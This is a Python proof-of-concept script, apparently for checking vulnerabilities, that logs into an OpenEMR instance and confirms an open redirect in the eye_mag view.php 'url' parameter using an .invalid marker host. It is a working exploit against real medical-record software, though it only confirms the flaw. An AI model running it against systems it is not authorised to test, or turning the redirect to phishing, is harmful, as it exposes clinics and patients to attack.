#!/usr/bin/env python3
"""CVE-2026-24847 — OpenEMR eye_mag/view.php open redirect via 'url'. Read/confirm-only.
Authenticated GET view.php?url=<marker> -> HTTP 302 Location:<marker>. run_poc.py interface."""
import argparse, sys
import requests
requests.packages.urllib3.disable_warnings()
def login(s,b,u,p,site):
    r=s.post(f"{b}/interface/main/main_screen.php?auth=login&site={site}",
        data={"new_login_session_management":"1","authProvider":"Default","authUser":u,"clearPass":p,"languageChoice":"1"},
        allow_redirects=False,timeout=30,verify=False)
    return r.status_code in(302,303) and "token_main" in r.headers.get("Location","")
def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--target",required=True);ap.add_argument("--user",default="admin")
    ap.add_argument("--password",default="");ap.add_argument("--site",default="default")
    ap.add_argument("--probe-file",default="http://amender-redirect-marker.invalid/oob")
    a=ap.parse_args();b=a.target.rstrip("/");marker=a.probe_file;s=requests.Session()
    if not login(s,b,a.user,a.password,a.site): print("[-] Auth failed",file=sys.stderr);sys.exit(2)
    print(f"[+] Authenticated as {a.user}")
    try:
        r=s.get(f"{b}/interface/forms/eye_mag/view.php",params={"url":marker,"site":a.site},
                allow_redirects=False,timeout=30,verify=False)
    except requests.RequestException as e: print(f"[!] {e}",file=sys.stderr);sys.exit(3)
    loc=r.headers.get("Location","")
    print(f"[*] view.php -> HTTP {r.status_code}, Location: {loc[:80]}")
    if r.status_code in(301,302,303,307,308) and marker in loc:
        print(f"[+] CONFIRMED: open redirect — Location header points to attacker-controlled {marker}");sys.exit(0)
    print("[-] Not confirmed (no external redirect).");sys.exit(2)
if __name__=="__main__": main()
